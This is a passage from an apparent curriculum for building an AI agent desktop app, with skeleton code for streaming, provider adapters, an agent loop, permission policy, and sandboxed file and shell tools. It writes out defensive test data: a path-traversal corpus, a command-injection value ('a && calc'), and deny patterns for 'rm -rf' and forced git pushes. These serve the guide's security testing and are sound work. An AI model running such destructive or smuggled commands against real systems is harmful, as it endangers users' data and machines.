| 20 | **Context construction & history management** | Token budgeting, compaction, pair invariant, caching, untrusted labeling (Section 9.1) | Context builder with compaction + tests | Show a case where naive truncation breaks tool pairs | 3, 5 | T1, T5 |
| 21 | **Error handling, logging, debugging** | Error taxonomy, retries, structured logs, audit, replay (Section 10) | Retry/backoff; diagnostics export; replay tool | Diagnose a seeded failure from logs only | all | T7 |
| 22 | **Security & authorization boundaries** | Threat model (Section 8.1), trust zones, injection posture, trifecta rule | Write a threat model for *your* app; run red-team scenarios | Present top-5 risks and the control and test for each | 11 | T7 |
| 23 | **Packaging, installation, updates, distribution** | Sidecar bundling, signing, updater, migrations, enterprise deployment (Section 11) | Signed(or test-signed) installer + update from a local server | Execute install → upgrade → uninstall on a clean VM | 12 | T7 |
| 24 | **Testing & production readiness** | Test pyramid, fake provider, contract tests, evals, readiness gate (Section 12) | Reach readiness checklist for current increment | Pass the checklist review; defend any unchecked items | 12 | T6, T7 |

### 13.2 Suggested sequence and pacing

```mermaid
flowchart LR
  subgraph A["Phase A - Foundations"]
    L1["L1"] --> L2["L2"] --> L3["L3"]
  end
  subgraph B["Phase B - Core chat"]
    L4["L4"] --> L5["L5"] --> L6["L6"] --> L7["L7"] --> L18["L18"]
  end
  subgraph C["Phase C - State"]
    L8["L8"] --> L20["L20"] --> L21["L21"]
  end
  subgraph D["Phase D - Tools"]
    L11["L11"] --> L12["L12"] --> L13["L13"]
  end
  subgraph E["Phase E - Local power"]
    L14["L14"] --> L15["L15"] --> L16["L16"] --> L17["L17"]
  end
  subgraph F["Phase F - Integrations"]
    L10["L10"] --> L9["L9"] --> L19["L19"]
  end
  subgraph G["Phase G - Ship"]
    L22["L22"] --> L23["L23"] --> L24["L24"]
  end
  A --> B --> C --> D --> E --> F --> G
```

Notes:

- Lessons are **taught in the order shown**, not strictly 1→24. Lessons 18 and 20–21 are introduced lightly early and deepened later (spiral curriculum).
- Security (L22) is **applied continuously** from L5 on, with the formal deep-dive late.
- Integration lessons (L9, L10) come *after* the native loop exists, so adapters have something to be compared against.

---

## 14. The 12 Build Increments (with Skeleton Code)

> **Rules:** design → implement → test → explain. Never generate the whole app at once. Each increment ends with a **demo + acceptance tests + short written decision record (ADR)**. A later increment may not start while an earlier increment's acceptance tests fail.

### 14.0 Repository layout (monorepo, ⚠️ suggested)

```
ai-desktop/
├─ apps/
│  ├─ desktop/                  # Electron shell + React UI (TypeScript)
│  │  ├─ src/main/              # window, harness spawn, IPC (privileged, tiny)
│  │  ├─ src/preload/           # contextBridge API (tiny, typed)
│  │  └─ src/renderer/          # React app (untrusted-ish: sandboxed)
│  └─ harness/                  # Python sidecar
│     ├─ harness/api/           # FastAPI routes, auth guard, SSE
│     ├─ harness/core/          # events, run manager, agent loop, context builder
│     ├─ harness/providers/     # base.py, hosted.py, openai_compat.py, fake.py
│     ├─ harness/runtimes/      # base.py, native.py, hermes_cli.py, hermes_acp.py
│     ├─ harness/tools/         # registry, pathguard, fs.py, shell.py, skills.py
│     ├─ harness/mcp/           # manager.py
│     ├─ harness/policy/        # engine.py, rules.py
│     ├─ harness/store/         # sqlite.py, migrations/
│     ├─ harness/sync/          # openwebui.py
│     └─ tests/
├─ packages/
│  └─ protocol/                 # JSON Schemas / TS types generated from pydantic events (single source of truth)
├─ docs/adr/                    # architecture decision records (one per decision)
└─ README.md
```

**Contract-first:** generate TypeScript types from the pydantic models (JSON Schema → `json-schema-to-typescript` 🟡) so UI and harness cannot drift.

**ADR template** (one file per decision in `docs/adr/`):

```
# ADR-00X: <decision>
Status: proposed | accepted | superseded
Context: what forces are at play
Options considered: A, B, C with pros/cons
Decision: what and why
Consequences: what becomes easier/harder, how to reverse it
Verification: facts checked (with links and dates)
```

---

### Increment 1 — Desktop app with a basic chat UI (fake model)

**Goal:** prove the whole loop UI ⇄ harness ⇄ events with **no real LLM**.

**Components:** Electron shell, React chat UI, FastAPI harness, fake provider, SSE streaming.

**Build steps**

1. Harness: `/v1/health`, `POST /v1/conversations/{id}/runs`, `GET /v1/runs/{id}/events`.
2. Fake provider that streams "Hello, world" token by token with delays.
3. Shell: spawn harness, pass token, expose connection info via preload.
4. UI: input box, message list, streaming text, Stop button.

**Skeleton — Run and subscription mechanism (harness):**

```python
# harness/core/run.py
import asyncio
from harness.events import Event, RunFinished

class Run:
    """One unit of work. Holds an in-memory event log and lets many viewers subscribe."""
    def __init__(self, run_id: str):
        self.id = run_id
        self.events: list[Event] = []          # persisted to SQLite from Increment 3 on
        self.done = False
        self.task: asyncio.Task | None = None  # the producer task (agent loop), cancellable
        self._cond = asyncio.Condition()       # wakes subscribers when events arrive

    async def emit(self, ev: Event) -> None:
        ev.run_id = self.id
        ev.seq = len(self.events) + 1          # seq is assigned HERE: single writer => total order
        async with self._cond:
            self.events.append(ev)
            if isinstance(ev, RunFinished):
                self.done = True               # set after the final event is appended
            self._cond.notify_all()

    async def subscribe(self, after_seq: int = 0):
        """Async generator of events with seq > after_seq. Supports resume (Last-Event-ID)."""
        idx = after_seq
        while True:
            async with self._cond:
                await self._cond.wait_for(lambda: len(self.events) > idx or self.done)
                batch = self.events[idx:]
                idx = len(self.events)
                finished = self.done           # evaluated under the lock => consistent with batch
            for ev in batch:
                yield ev
            if finished:
                return
```

```python
# harness/api/runs.py
import asyncio, uuid
from fastapi import APIRouter, Header, Depends, HTTPException
from fastapi.responses import StreamingResponse
from harness.security import auth_guard

router = APIRouter(dependencies=[Depends(auth_guard)])   # EVERY route is behind the guard
RUNS: dict[str, "Run"] = {}

@router.post("/v1/conversations/{conv_id}/runs", status_code=202)
async def start_run(conv_id: str, body: dict):
    run = Run(uuid.uuid4().hex)
    RUNS[run.id] = run
    # Fire-and-forget producer. The HTTP request returns immediately: the run outlives the request.
    run.task = asyncio.create_task(run_native(run, conv_id, body["text"]))
    return {"run_id": run.id}

@router.get("/v1/runs/{run_id}/events")
async def stream_events(run_id: str, last_event_id: str | None = Header(default=None)):
    # FastAPI maps the `last_event_id` parameter to the "Last-Event-ID" header
    run = RUNS.get(run_id)
    if not run:
        raise HTTPException(404)
    async def gen():
        async for ev in run.subscribe(after_seq=int(last_event_id or 0)):
            # SSE frame format: "id:", "event:", "data:" lines, blank line terminates the frame
            yield f"id: {ev.seq}\nevent: {ev.type}\ndata: {ev.model_dump_json()}\n\n"
    return StreamingResponse(gen(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})

@router.post("/v1/runs/{run_id}/cancel")
async def cancel(run_id: str):
    run = RUNS[run_id]
    if run.task and not run.task.done():
        run.task.cancel()      # raises CancelledError inside the loop => finally-blocks clean up children
    return {"ok": True}
```

**Skeleton — Spawning the harness from the shell (TypeScript, main process):**

```ts
// main/harness.ts
import { spawn, ChildProcess } from "node:child_process";
import { randomBytes } from "node:crypto";
import readline from "node:readline";

export interface HarnessInfo { baseUrl: string; token: string; }

export async function startHarness(exePath: string): Promise<{ info: HarnessInfo; proc: ChildProcess }> {
  const token = randomBytes(32).toString("hex");              // per-launch secret, memory only
  const proc = spawn(exePath, [], {
    env: { ...process.env, HARNESS_TOKEN: token },            // pass via env, NOT argv (argv is visible to other processes)
    stdio: ["ignore", "pipe", "pipe"],
    windowsHide: true,
  });
  // Contract: harness prints ONE JSON line on stdout when ready: {"event":"ready","port":54321}
  const rl = readline.createInterface({ input: proc.stdout! });
  const port: number = await new Promise((resolve, reject) => {
    const t = setTimeout(() => reject(new Error("harness start timeout")), 15_000);
    rl.on("line", (line) => {
      try {
        const msg = JSON.parse(line);
        if (msg.event === "ready") { clearTimeout(t); resolve(msg.port); }
      } catch { /* ignore non-JSON log lines */ }
    });
    proc.on("exit", (code) => reject(new Error(`harness exited early: ${code}`)));
  });
  return { info: { baseUrl: `http://127.0.0.1:${port}`, token }, proc };
}
```

**Skeleton — SSE consumption and state reducer (renderer, TypeScript):**

```ts
// renderer/lib/stream.ts
// EventSource cannot send an Authorization header, so we parse SSE manually from fetch().
export async function* streamEvents(
  baseUrl: string, token: string, runId: string, afterSeq = 0, signal?: AbortSignal
): AsyncGenerator<HarnessEvent> {
  const res = await fetch(`${baseUrl}/v1/runs/${runId}/events`, {
    headers: { Authorization: `Bearer ${token}`, "Last-Event-ID": String(afterSeq) },
    signal,
  });
  if (!res.ok || !res.body) throw new Error(`stream failed: ${res.status}`);
  const reader = res.body.pipeThrough(new TextDecoderStream()).getReader();
  let buf = "";
  while (true) {
    const { value, done } = await reader.read();
    if (done) return;
    buf += value;
    let i: number;
    while ((i = buf.indexOf("\n\n")) >= 0) {           // a blank line terminates one SSE frame
      const frame = buf.slice(0, i); buf = buf.slice(i + 2);
      const data = frame.split("\n").filter(l => l.startsWith("data:")).map(l => l.slice(5).trim()).join("\n");
      if (data) yield HarnessEventSchema.parse(JSON.parse(data));   // zod: never trust the wire
    }
  }
}

// renderer/state/chat.ts : UI state is a PURE REDUCER over events (like a state machine).
export function reduce(state: ChatState, ev: HarnessEvent): ChatState {
  switch (ev.type) {
    case "text.delta": {
      const last = state.messages.at(-1);
      if (last?.id === ev.message_id) return { ...state, messages: [...state.messages.slice(0, -1), { ...last, text: last.text + ev.text }] };
      return { ...state, messages: [...state.messages, { id: ev.message_id, role: "assistant", text: ev.text }] };
    }
    case "permission.requested": return { ...state, approvals: { ...state.approvals, [ev.request_id]: ev } };
    case "permission.resolved": { const { [ev.request_id]: _, ...rest } = state.approvals; return { ...state, approvals: rest }; }
    case "run.finished": return { ...state, running: false };
    default: return state;
  }
}
```

**Pitfalls**

- **CORS:** a renderer served from `file://`/custom protocol calling `http://127.0.0.1:PORT` is cross-origin. Add `CORSMiddleware` with an **explicit** origin list (never `*`), allowing the `Authorization` and `Last-Event-ID` headers.
- Print the ready JSON line **only after** the socket is bound. Bind port `0` and report the actual port.
- Render markdown with sanitization from the very first increment.

**Acceptance tests:** (1) Typing a message streams fake tokens in order. (2) Stop cancels within 1 s. (3) Killing the harness shows a recoverable error in the UI. (4) A request without the token gets 401. (5) `curl` from another terminal without the token fails.

**Exit assessment:** explain, without notes, why start-run and stream are separate endpoints.

---

### Increment 2 — Connect to a hosted LLM API (cloud provider)

**Goal:** replace the fake provider with real streaming, keep the UI untouched (proof of the port).

**Components:** `HostedProvider`, `OpenAICompatProvider`, secret storage, error mapping.

**Internal neutral message blocks** (history is stored provider-neutral; adapters translate):

```python
# Neutral blocks stored in message.content_json
# {"type":"text","text":"..."}
# {"type":"tool_call","id":"c1","name":"fs.read","args":{...}}            (assistant)
# {"type":"tool_result","call_id":"c1","content":"...","ok":true}         (tool role)
```

```python
# harness/providers/hosted.py   (educational skeleton, verify against current SDK docs)
import vendor_sdk  # your cloud provider's SDK
from .base import ChatRequest, PText, PToolCall, PUsage, PStop

class HostedProvider:
    name = "hosted"
    # Capabilities are per-model facts: verify (docs) before trusting these numbers.
    capabilities = {"tools": True, "vision": True, "streaming_tool_args": False}

    def __init__(self, get_api_key):           # callable => key fetched at call time from the OS store, not held long-term
        self._get_key = get_api_key

    @staticmethod
    def _to_vendor(messages):
        """Translate neutral history -> vendor-native messages format."""
        out = []
        for m in messages:
            if m.role == "user":
                out.append({"role": "user", "content": m.content})
            elif m.role == "assistant":
                blocks = []
                for b in m.content:
                    if b["type"] == "text":
                        blocks.append({"type": "text", "text": b["text"]})
                    elif b["type"] == "tool_call":
                        blocks.append({"type": "tool_use", "id": b["id"], "name": b["name"], "input": b["args"]})
                out.append({"role": "assistant", "content": blocks})
            elif m.role == "tool":
                # This vendor schema expects tool results inside a USER message
                out.append({"role": "user", "content": [
                    {"type": "tool_result", "tool_use_id": b["call_id"], "content": b["content"],
                     "is_error": not b["ok"]} for b in m.content]})
        return out

    async def stream(self, req: ChatRequest):
        client = vendor_sdk.AsyncClient(api_key=self._get_key())
        system = "\n\n".join(m.content for m in req.messages if m.role == "system")
        kwargs = dict(model=req.model, max_tokens=req.max_tokens, system=system,
                      messages=self._to_vendor([m for m in req.messages if m.role != "system"]))
        if req.tools:
            kwargs["tools"] = [{"name": t.name, "description": t.description, "input_schema": t.input_schema}
                               for t in req.tools]
        async with client.messages.stream(**kwargs) as s:
            async for text in s.text_stream:           # incremental text
                yield PText(text=text)
            final = await s.get_final_message()        # complete message incl. tool_use blocks
        for block in final.content:
            if block.type == "tool_use":
                yield PToolCall(id=block.id, name=block.name, args=block.input)
        yield PUsage(input_tokens=final.usage.input_tokens, output_tokens=final.usage.output_tokens)
        yield PStop(reason="tool_use" if final.stop_reason == "tool_use" else "end_turn")
```

```python
# harness/providers/openai_compat.py : covers Open WebUI, vLLM, Ollama, NIM (verify each server's quirks)
import json
from openai import AsyncOpenAI

class OpenAICompatProvider:
    def __init__(self, name, base_url, get_api_key=lambda: "none", capabilities=None):
        self.name, self._base, self._get_key = name, base_url, get_api_key
        self.capabilities = capabilities or {"tools": True, "streaming_tool_args": True}

    async def stream(self, req):
        client = AsyncOpenAI(base_url=self._base, api_key=self._get_key())
        kwargs = dict(model=req.model, messages=self._to_openai(req.messages), stream=True)
        if req.tools and self.capabilities.get("tools"):
            kwargs["tools"] = [{"type": "function", "function": {
                "name": t.name, "description": t.description, "parameters": t.input_schema}} for t in req.tools]
        acc: dict[int, dict] = {}                      # tool-call fragments arrive in pieces: accumulate by index
        finish = None
        async for chunk in await client.chat.completions.create(**kwargs):
            if not chunk.choices:
                continue
            ch = chunk.choices[0]
            if ch.delta.content:
                yield PText(text=ch.delta.content)
            for tc in ch.delta.tool_calls or []:
                slot = acc.setdefault(tc.index, {"id": "", "name": "", "args": ""})
                if tc.id: slot["id"] = tc.id
                if tc.function and tc.function.name: slot["name"] = tc.function.name
                if tc.function and tc.function.arguments: slot["args"] += tc.function.arguments
            finish = ch.finish_reason or finish
        for slot in acc.values():
            try:
                args = json.loads(slot["args"] or "{}")
            except json.JSONDecodeError:
                # Local/open-weight models frequently emit malformed JSON. Surface it as a tool error
                # so the loop can ask the model to retry, instead of crashing the run.
                args = {"__invalid_json__": slot["args"]}
            yield PToolCall(id=slot["id"], name=slot["name"], args=args)
        yield PStop(reason="tool_use" if acc else "end_turn")
```

**Pitfalls:** key retrieval via `keyring` at call time. Map vendor errors → stable codes (`provider.rate_limited` etc.). Honor `Retry-After`. Model names change: never hard-code them, so make them configuration, and list current ones from the provider's documented model list. (Read current model strings from the provider's docs ⚠️ verify at build time.)

**Acceptance tests:** (1) Recorded-response contract tests produce identical canonical events for both providers. (2) Invalid API key → `provider.auth_failed`, no secret in logs. (3) 429 → retry with backoff visible in events. (4) Cancel closes the HTTP stream (verify the connection actually closes).

---

### Increment 3 — Conversations, sessions and workspaces

**Goal:** durable state, multiple conversations, workspace as an isolation boundary.

**Components:** SQLite store (Section 7), migrations, event persistence, context builder (Section 9.1), sidebar UI.

**Skeleton — store essentials:**

```python
# harness/store/sqlite.py
import sqlite3, json, time

def connect(path):
    db = sqlite3.connect(path, isolation_level=None)   # autocommit; use explicit BEGIN for multi-statement units
    db.execute("PRAGMA journal_mode=WAL")               # readers don't block the writer
    db.execute("PRAGMA foreign_keys=ON")
    return db

MIGRATIONS = [  # forward-only. Never edit an applied migration: append a new one.
    "CREATE TABLE workspace(...)", "CREATE TABLE conversation(...)",  # see Section 7.2
]

def migrate(db):
    v = db.execute("PRAGMA user_version").fetchone()[0]
    for i, sql in enumerate(MIGRATIONS[v:], start=v):
        db.executescript("BEGIN;" + sql + f";PRAGMA user_version={i+1};COMMIT;")
```

**Acceptance tests:** (1) Restart harness → conversations and history intact. (2) Kill harness mid-run → run marked `error`, partial message `incomplete`. (3) Context builder never splits a tool_call/tool_result pair (property test). (4) Replaying an event log reproduces the final UI state byte-for-byte.

---

### Increment 4 — Connect an existing agent runtime (native loop first, then Hermes spike)

**Goal:** introduce the **AgentRuntime port**. The native loop is runtime #1. Hermes is runtime #2 to prove the port is real.

**Skeleton — the native agent loop (the heart of the harness):**

```python
# harness/runtimes/native.py   (educational skeleton)
MAX_ITERATIONS = 12   # hard bound: like a watchdog. Prevents infinite tool loops.

async def run_native(run, deps, conversation_id: str, user_text: str):
    try:
        await run.emit(RunStarted(conversation_id=conversation_id, provider=deps.provider.name, model=deps.model))
        history = deps.store.append_user_message(conversation_id, user_text)

        for _ in range(MAX_ITERATIONS):
            req = deps.context.build(conversation_id, history, tools=deps.tools.specs_for(deps.workspace))
            text_parts, calls = [], []
            msg_id = new_id()

            # --- 1) call the model, translate provider chunks to canonical events
            async for item in deps.provider.stream(req):
                match item:
                    case PText(text=t):
                        text_parts.append(t)
                        await run.emit(TextDelta(message_id=msg_id, text=t))
                    case PToolCall() as c:
                        calls.append(c)
                        await run.emit(ToolCallRequested(call_id=c.id, tool=c.name, args=c.args,
                                                         args_hash=canonical_hash(c.args)))
                    case PUsage() as u:
                        await run.emit(Usage(input_tokens=u.input_tokens, output_tokens=u.output_tokens))

            history = deps.store.append_assistant(conversation_id, msg_id, text_parts, calls)
            if not calls:                       # model finished its turn
                await run.emit(RunFinished(reason="completed")); return

            # --- 2) execute tools (sequential first; parallelize only read-only tools later)
            results = []
            for c in calls:
                results.append(await execute_tool_call(run, deps, c))   # policy + approval + sandbox inside
            history = deps.store.append_tool_results(conversation_id, results)

        await run.emit(RunFinished(reason="max_iterations"))
    except asyncio.CancelledError:
        # User pressed Stop. Clean up children, persist partial state, then re-raise-or-finish.
        await run.emit(RunFinished(reason="cancelled")); raise
    except Exception as e:
        deps.log.exception("run failed")                       # full traceback to LOG only
        await run.emit(RunError(code="harness.internal", message="Internal error", retryable=False))
        await run.emit(RunFinished(reason="error"))
```

**Hermes spike (⚠️ transport to be chosen after reading `llms.txt`):**

```python
# harness/runtimes/hermes_cli.py : the SIMPLEST possible adapter. Limited by design: text only, no live tool events.
# Docs show a one-shot mode (hermes chat -q '...') ✅. Profiles live under ~/.hermes/profiles/<name>/ ✅.
import asyncio, os

class HermesCliRuntime:
    name = "hermes-cli"
    async def run_once(self, run, prompt: str, profile: str | None, workspace: str):
        env = {k: v for k, v in os.environ.items() if k in SAFE_ENV}          # allowlist: do not leak your env
        if profile:
            env["HERMES_HOME"] = hermes_profile_dir(profile)                  # ⚠️ verify how profiles are selected
        proc = await asyncio.create_subprocess_exec(
            "hermes", "chat", "-q", prompt,                                    # argv list, NO shell
            cwd=workspace, env=env,
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE)
        async for line in proc.stdout:
            await run.emit(TextDelta(message_id=run.msg_id, text=line.decode(errors="replace")))
        await proc.wait()
```

Then evaluate the **ACP** route (Hermes advertises an ACP server for IDEs ✅). ACP would give structured session/tool/approval events, which is what the permission bridge needs. ⚠️ Read the ACP spec and Hermes docs first. Do not assume capabilities.

**Acceptance tests:** (1) The same UI works against `native` and `hermes-*` runtimes with no UI code change. (2) Switching runtime per conversation works. (3) Hermes runs with a restricted `cwd`/env and cannot read outside the workspace *in your own test* (prove it, do not assume).

---

### Increment 5 — Tools and MCP

**Goal:** a registry of tools, generic MCP client, safe defaults.

**Skeleton — tool registry and validation:**

```python
# harness/tools/registry.py
from jsonschema import validate, ValidationError   # pip: jsonschema

class ToolRegistry:
    def __init__(self): self._tools: dict[str, Tool] = {}
    def register(self, tool: Tool): self._tools[tool.meta.name] = tool
    def get(self, name): return self._tools.get(name)
    def specs_for(self, workspace) -> list[ToolSpec]:
        # Only expose tools allowed in this workspace/mode: do not even TELL the model about forbidden tools.
        return [ToolSpec(name=t.meta.name, description=t.meta.description, input_schema=t.meta.input_schema)
                for t in self._tools.values() if workspace.allows(t)]

async def execute_tool_call(run, deps, call):
    tool = deps.tools.get(call.name)
    if tool is None:
        return tool_result(call, ok=False, text=f"Unknown tool {call.name}")
    try:
        validate(call.args, tool.meta.input_schema)          # model args are UNTRUSTED input: validate first
    except ValidationError as e:
        return tool_result(call, ok=False, text=f"Invalid arguments: {e.message}")

    decision = deps.policy.evaluate(tool, call.args, deps.workspace)       # see Increment 6
    if decision.effect == "deny":
        await deps.audit.write("deny", call, decision.reason)
        return tool_result(call, ok=False, text=f"Denied: {decision.reason}")
    if decision.effect == "ask":
        preview = await tool.preview(call.args, deps.ctx)
        req = PermissionRequested(call_id=call.id, summary=tool.meta.description[:80], preview=preview, risk=tool.meta.risk)
        await run.emit(req)
        # Suspend this coroutine (NOT a thread) until the user answers or timeout. Default = deny.
        answer = await deps.permissions.wait(req.request_id, call_id=call.id,
                                             args_hash=canonical_hash(call.args), timeout=300)
        await run.emit(PermissionResolved(request_id=req.request_id, decision=answer.decision, decided_by=answer.by))
        if answer.decision == "deny":
            return tool_result(call, ok=False, text="User denied this action.")

    await run.emit(ToolStarted(call_id=call.id))
    chunks = []
    async for chunk in tool.run(call.args, deps.ctx):          # tool streams output chunks
        await run.emit(ToolOutputDelta(call_id=call.id, stream=chunk.stream, text=chunk.text))
        chunks.append(chunk.text)
    text, truncated = bound(("".join(chunks)), max_chars=20_000)   # protect the context window
    await run.emit(ToolCompleted(call_id=call.id, ok=True, result_summary=text, truncated=truncated))
    return tool_result(call, ok=True, text=text)
```

**Skeleton — MCP client manager (⚠️ SDK API is evolving with the 2026-07-28 stateless spec. Treat as concept sketch and read the current SDK docs):**

```python
# harness/mcp/manager.py : concept sketch using the official Python SDK's classic stdio client shape
from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

class McpServer:
    def __init__(self, cfg):                   # cfg: command, args, env allowlist, trust level, pinned version
        self.cfg = cfg
    async def connect(self, stack):            # stack: contextlib.AsyncExitStack owned by the manager
        params = StdioServerParameters(command=self.cfg.command, args=self.cfg.args,
                                       env=self.cfg.safe_env())     # explicit env allowlist: never inherit everything
        read, write = await stack.enter_async_context(stdio_client(params))
        self.session = await stack.enter_async_context(ClientSession(read, write))
        await self.session.initialize()        # ⚠️ spec 2026-07-28 retires the initialize handshake: SDK may differ
        self.tools = (await self.session.list_tools()).tools

    def as_harness_tools(self):
        for t in self.tools:
            # MCP tools declare no trustworthy side-effect flag => assume side_effects=True, risk by trust level.
            yield McpToolAdapter(server=self, tool=t, side_effects=True, risk=self.cfg.risk)

class McpToolAdapter:
    async def run(self, args, ctx):
        result = await self.server.session.call_tool(self.tool.name, args)
        for block in result.content:           # text, image, resource blocks
            if block.type == "text":
                yield ToolChunk(stream="stdout", text=block.text)
```

**MCP learning checklist:** roles (host/client/server) · transports (stdio for local servers, HTTP for remote) · primitives (tools, resources, prompts) · what changed in **2026-07-28** ✅ (stateless requests, `_meta`, `Mcp-Method`/`Mcp-Name` headers, MRTR, CIMD over DCR, extensions: Apps, Tasks) · auth for remote servers (OAuth; Enterprise-Managed Authorization listed as a stable extension by one guide ✅/⚠️) · threats (tool-description injection, token passthrough, over-broad scopes).

**Acceptance tests:** (1) Connect a reference MCP server, call a tool end-to-end. (2) A crashing server doesn't crash the run. (3) MCP output is truncated and labeled untrusted. (4) A tool with schema violations is rejected before reaching the server.

---

### Increment 6 — Permission-controlled local file access

**Goal:** the model can read/search/write files in a workspace **only** within policy.

**Skeleton — policy engine:**

```python
# harness/policy/engine.py
from dataclasses import dataclass
from typing import Literal

@dataclass
class Decision:
    effect: Literal["allow", "deny", "ask"]
    reason: str

class PolicyEngine:
    def __init__(self, enterprise_rules, store): ...

    def evaluate(self, tool, args, ws) -> Decision:
        # 1) Enterprise/admin deny rules win over everything (deny-wins ordering)
        if self.enterprise.denies(tool.meta.name, args):
            return Decision("deny", "blocked by internal policy")
        # 2) Workspace mode gates
        if ws.mode == "locked":
            return Decision("deny", "workspace is locked")
        if ws.mode == "read_only" and tool.meta.side_effects:
            return Decision("deny", "workspace is read-only")
        # 3) Resource scope: every path the tool touches must be inside the workspace jail
        try:
            for p in tool.paths(args):                 # tools declare which paths an invocation touches
                resolve_inside(ws.root, p)
                if self.is_sensitive(p):               # .env, .git/config, *.pem ... require explicit allow
                    return Decision("ask", f"sensitive file: {p}")
        except PermissionDenied as e:
            return Decision("deny", str(e))
        # 4) Explicit allow rules (user-created "always allow in this folder")
        if self.store.has_allow_rule(ws.id, tool.meta.name, args):
            return Decision("allow", "matches saved rule")
        # 5) Safe default: reads in workspace allowed, anything with side effects asks
        if not tool.meta.side_effects and ws.mode in ("ask", "auto_scoped"):
            return Decision("allow", "read inside workspace")
        return Decision("ask", "action has side effects")
```

**Skeleton — a safe write tool with preview and atomic replace:**

```python
# harness/tools/fs.py
import difflib, os, tempfile
from pathlib import Path

class FsWrite:
    meta = ToolMeta(name="fs.write", description="Write a text file inside the workspace (shows a diff first).",
                    input_schema={"type":"object","required":["path","content"],
                                  "properties":{"path":{"type":"string"},"content":{"type":"string"}}},
                    side_effects=True, risk="medium", scopes=["fs:write"])

    def paths(self, args): return [args["path"]]

    async def preview(self, args, ctx):
        p = resolve_inside(ctx.workspace.root, args["path"])
        old = p.read_text(encoding="utf-8", errors="replace") if p.exists() else ""
        diff = "".join(difflib.unified_diff(old.splitlines(True), args["content"].splitlines(True),
                                            fromfile=str(p), tofile=str(p)))
        return {"path": str(p), "diff": diff, "is_new": not p.exists()}

    async def run(self, args, ctx):
        p = resolve_inside(ctx.workspace.root, args["path"])       # RE-CHECK at execution time (TOCTOU)
        p.parent.mkdir(parents=True, exist_ok=True)
        ctx.undo.snapshot(p)                                       # keep a backup => user can undo
        fd, tmp = tempfile.mkstemp(dir=p.parent)                   # temp file in SAME directory => atomic replace
        with os.fdopen(fd, "w", encoding="utf-8", newline="") as f:
            f.write(args["content"]); f.flush(); os.fsync(f.fileno())
        os.replace(tmp, p)                                         # atomic on same volume
        yield ToolChunk(stream="info", text=f"Wrote {p}")
```

**Also build:** `fs.read` (size cap, binary detection, encoding), `fs.list`, `fs.search` (glob + grep honoring ignore rules), `fs.edit` (exact-string replace with uniqueness check, which is more reliable than whole-file rewrite for large files).

**Security test corpus (minimum):** `..\..\x`, absolute paths, `C:\Windows\...`, UNC, junction to outside, symlink to outside, `CON`/`NUL`, trailing dots/spaces (`file.txt.`), 8.3 names, alternate data stream `a.txt:s`, mixed case, `\\?\` prefix, very long paths, Unicode normalization tricks. **Write the corpus before the implementation** (test-first).

**Acceptance tests:** every corpus path is denied or contained. Approval for `fs.write` of file A cannot be replayed for file B (hash binding). Undo restores the previous content.

---

### Increment 7 — Controlled command execution

**Goal:** run approved commands safely, stream output, kill reliably.

```python
# harness/tools/shell.py   (educational skeleton)
import asyncio, os, psutil

SAFE_ENV_KEYS = {"PATH", "SystemRoot", "TEMP", "TMP", "USERPROFILE"}   # allowlist: never forward API keys/tokens
MAX_OUTPUT = 200_000   # bytes: hard cap to protect memory and context

class ShellRun:
    meta = ToolMeta(name="shell.run", description="Run a program with arguments (no shell) in the workspace.",
                    input_schema={"type":"object","required":["argv"],
                                  "properties":{"argv":{"type":"array","items":{"type":"string"}, "minItems":1},
                                                "timeout_s":{"type":"integer","maximum":600}}},
                    side_effects=True, risk="high", scopes=["exec"])

    async def preview(self, args, ctx):
        return {"command_line": " ".join(args["argv"]), "cwd": str(ctx.workspace.root)}   # show EXACTLY this to the user

    async def run(self, args, ctx):
        argv = args["argv"]                              # a LIST. Never build a shell string from model output.
        env = {k: v for k, v in os.environ.items() if k in SAFE_ENV_KEYS}
        proc = await asyncio.create_subprocess_exec(     # exec, NOT shell: no pipes, &&, redirection injection
            *argv, cwd=str(ctx.workspace.root), env=env,
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
            creationflags=CREATE_NEW_PROCESS_GROUP_WINDOWS)   # Windows: own group => can signal tree; add Job Object next
        total = 0
        async def pump(stream, name):
            nonlocal total
            while chunk := await stream.read(4096):
                total += len(chunk)
                if total > MAX_OUTPUT: kill_tree(proc.pid); return     # cap runaway output
                yield_queue.put_nowait(ToolChunk(stream=name, text=chunk.decode(errors="replace")))
        try:
            await asyncio.wait_for(asyncio.gather(pump(proc.stdout,"stdout"), pump(proc.stderr,"stderr"), proc.wait()),
                                   timeout=args.get("timeout_s", 60))
        except (asyncio.TimeoutError, asyncio.CancelledError):
            kill_tree(proc.pid); raise                    # timeout or user Stop: kill the WHOLE tree, not just the parent
        yield ToolChunk(stream="info", text=f"exit code {proc.returncode}")

def kill_tree(pid: int):
    try:
        parent = psutil.Process(pid)
        for child in parent.children(recursive=True): child.kill()
        parent.kill()
    except psutil.NoSuchProcess:
        pass
# Concept: a Windows Job Object with JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE guarantees children die if the harness dies.
# (pywin32 / ctypes; learn it in Lesson 17.) Without it, orphaned processes outlive the app.
```

(The `yield_queue` plumbing is simplified here. In the lesson you will implement it with an `asyncio.Queue` feeding an async generator.)

**Command policy ideas:** allowlist by program (`git`, `python`, `pytest`, `node`), argument rules (deny `git push --force`, deny `rm -rf` patterns), block interpreters-with-eval flags unless approved, cwd always inside workspace, network off unless approved (container/WSL2 backends can enforce this, a plain process cannot).

**Acceptance tests:** `argv=["echo","a && calc"]` prints literally and launches nothing. Timeout kills grandchildren. Output flood is capped. Stop kills the tree within 2 s. After harness kill, no orphan processes remain.

---

### Increment 8 — Open WebUI integration

**Goal (staged, because only part of the API is verified):**

| Stage | Integration | Verified? |
|---|---|---|
| 8a | Open WebUI as **model provider** (OpenAI-compatible) | ✅ |
| 8b | Use Open WebUI **knowledge/files** from the desktop app | ✅ endpoints listed in docs |
| 8c | **Import** existing conversations (read-only) | 🟡 discover endpoints from your instance's OpenAPI |
| 8d | Two-way **sync** | 🟡 design after 8c; may be undesirable |

```python
# Stage 8a: zero new code besides config, thanks to the provider port.
# Open WebUI docs show OpenAI clients using base_url = <server>/api, Bearer API key. ✅
owui = OpenAICompatProvider(
    name="openwebui",
    base_url="https://owui.example.company/api",
    get_api_key=lambda: keyring.get_password("ai-desktop", "owui_api_key"),
)
# Models come from GET /api/models ✅ (includes workspace models you configured in Open WebUI).
